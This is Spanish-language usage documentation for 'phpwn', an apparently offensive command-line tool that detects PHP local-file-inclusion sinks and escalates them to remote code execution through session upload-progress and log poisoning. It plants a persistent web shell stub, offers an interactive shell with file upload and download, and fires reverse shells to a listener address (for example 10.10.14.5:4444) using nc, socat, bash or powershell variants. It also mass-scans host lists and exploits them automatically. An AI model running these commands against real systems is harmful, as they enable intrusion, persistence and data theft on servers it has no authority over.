# Comandos

Todos los comandos comparten salida en color (se apaga sola cuando la salida
no es una terminal; `--color always` la fuerza), `--json` para máquinas,
`--proxy` para Burp/ZAP y `--no-icons` para consolas sin UTF-8.

`exploit`, `shell` y `revshell` muestran la cadena como tres fases
(`01 DISCOVER`, `02 POISON`, `03 EXECUTE`) con marcas de tiempo `[mm:ss.d]` y
una barra de progreso en la ventana; en salida no interactiva la barra
desaparece y queda el registro limpio.

## Códigos de salida

| Código | Significado |
|---|---|
| 0 | Éxito: sink confirmado, RCE, sesión o `--dry-run` correcto |
| 1 | Sin sink, sin RCE, sin sesión, fallo de red u objetivo inválido |
| 2 | Uso incorrecto: dos objetivos donde va uno, `-c` con `--php` a la vez |
| 130 | Interrumpido con Ctrl-C |

`diagnose` y `probe` devuelven 1 cuando el sink es `none`: así un `for` sobre
objetivos se detiene donde debe.

## diagnose

La matriz. Manda la misma ruta imposible con cada candidato y clasifica:

| Veredicto | Qué significa |
|---|---|
| `confirmed` | `/etc/passwd`, `php://filter` o `C:/Windows/win.ini` se leyeron: es un `include()` |
| `reactive` | La respuesta cambia, pero no se probó lectura de ficheros |
| `ignored` | Respuesta idéntica al baseline: el router no lee el parámetro |
| `unknown` | Diferencia pequeña o respuesta volátil |

```bash
phpwn diagnose https://objetivo/ -v
phpwn diagnose https://objetivo/ --param-wordlist params.txt --json
```

Con `--json` el objeto lleva `fingerprint` y `report`; `report.probes` es la
matriz completa. Sin `--json`, las tres primeras pistas de framework salen
como `next`.

## probe

Huella y veredicto de sink, en una línea por objetivo. Acepta varios
objetivos y `-w` hilos, y solo devuelve 0 si hay sink `confirmed` o
`reactive`.

```bash
phpwn probe https://a/ https://b/ -w 4
cat hosts.txt | phpwn probe -w 8 --json
```

## exploit

La cadena. Antes de disparar vuelve a hacer `diagnose`; si no hay sink, no
pierde la carrera.

```bash
phpwn exploit https://objetivo/ --lfi-param page -c 'id; uname -a'
phpwn exploit https://objetivo/ --lfi-param page -c 'id' --dry-run
phpwn exploit https://objetivo/ --php 'echo get_current_user();'
phpwn exploit https://objetivo/ --php-file payload.php
```

| Opción | Efecto |
|---|---|
| `-c`, `--command` | Comando (repetible: los siguientes usan el stub) |
| `--php CODE` | Evalúa PHP en vez de lanzar comando (sobrevive a `disable_functions`) |
| `--php-file FILE` | El código PHP se lee de un fichero |
| `--lfi-param` | Parámetro del sink, si ya lo sabes |
| `--param-wordlist FILE` | Tus candidatos a parámetro, uno por línea |
| `--where query\|post\|cookie` | Dónde va el parámetro (por defecto `query`) |
| `--inject TMPL` | Plantilla de URL; `{PATH}`, `{PARAM}`, `{VALUE}` |
| `--save-path DIR` | `session.save_path` conocido; evita adivinar |
| `--save-depth N` | Profundidad de `save_path` (`2;/tmp/s` → `N=2`) |
| `--rounds N` | Ventanas de envenenado (por defecto 3) |
| `--window SEC` | Segundos que la subida aguanta abierta (por defecto 8) |
| `--chunk-bytes`, `--chunk-delay` | Ritmo del cuerpo lento |
| `--poll-workers N` | Hilos del poller |
| `--dry-run` | Huella y muestra qué mandaría, sin escribir nada |
| `--clean` | Borra el stub al terminar |
| `--no-stub` | No planta el stub persistente |
| `--no-fallback` | Sin log poisoning si la sesión falla |
| `--force` | Intenta aunque `upload_progress` esté Off |

`-c` y `--php` son excluyentes: el comando sale por `system` y el código por
`eval`, y mezclarlos en la misma corrida no tiene sentido.

## shell

Igual que `exploit`, pero deja una shell. La shell usa el stub, así que cada
orden es una sola petición.

```bash
phpwn shell https://objetivo/ --lfi-param page
```

Dentro:

| Orden | Qué hace |
|---|---|
| `id`, `ls`, … | Comandos del sistema por el gancho `c` |
| `.php CODE` | Evalúa PHP por el gancho `p` (sin `system`) |
| `.upload LOCAL REMOTE` | Sube un fichero, en trozos base64 |
| `.download REMOTO [LOCAL]` | Baja un fichero |
| `.tty` | Cómo subir a un TTY completo (pty, stty, TERM) |
| `.info` | Objetivo, parámetro, ruta de sesión y stub |
| `.cleanup` | Borra el stub del objetivo |
| `exit` | Salir |

`--clean` no se aplica aquí: el stub tiene que sobrevivir hasta que salgas.

## revshell

Sube el RCE a una reverse shell. Levanta un listener local, dispara las
variantes en orden hasta que una conecta y te deja la sesión cruda.

```bash
phpwn revshell https://objetivo/ --lhost 10.10.14.5 --lport 4444
phpwn revshell https://objetivo/ --payload nc-mkfifo --wait 10
```

| Opción | Efecto |
|---|---|
| `--lhost IP` | Dirección de retorno (por defecto se autodetecta) |
| `--lport N` | Puerto de retorno (por defecto 4444) |
| `--laddr IP` | Interfaz local donde escuchar (por defecto 0.0.0.0) |
| `--payload NAME` | Fuerza una variante: `bash`, `sh`, `php`, `nc-mkfifo`, `nc -e`, `busybox-nc`, `socat`, `python3`, `python`, `perl` (y `powershell` en Windows) |
| `--wait SEC` | Espera por variante (por defecto 6) |

En un objetivo Windows la variante `powershell` va primero. La sesión es
cruda: `exit` la cierra, Ctrl-C vuelve a phpwn.

## listen

El listener suelto, por si la shell viene de otro sitio.

```bash
phpwn listen --lport 4444
phpwn listen --laddr 127.0.0.1 --lport 9001 --wait 60
```

## scan

Barrido en paralelo con hilos por objetivo.

```bash
phpwn scan -f hosts.txt -w 8
phpwn scan -f hosts.txt -w 8 --exploit -c 'id'
```

`scan` no adivina sinks por su cuenta: reutiliza `diagnose` en cada host y
solo lanza la cadena en los que responden.

## Opciones comunes

| Opción | Efecto |
|---|---|
| `-k`, `--insecure` | No valida TLS |
| `--timeout SEC` | Timeout por petición |
| `--proxy URL` | Todo el tráfico por el proxy (`http://127.0.0.1:8080`); la carrera usa CONNECT |
| `--rate N` | Máximo de peticiones por minuto (bucket compartido) |
| `--retries N` | Reintentos en 429 y 5xx (respeta `Retry-After`) |
| `-H 'K: V'` | Cabecera extra, repetible |
| `-A` | User-Agent |
| `--json` | Salida JSON en stdout |
| `-o DIR` | Directorio de evidencia |
| `--no-evidence` | No escribe evidencia |
| `--no-icons` | Etiquetas ASCII (`[+]` en vez de ✔) |
| `-q`, `-v` | Menos o más detalle |
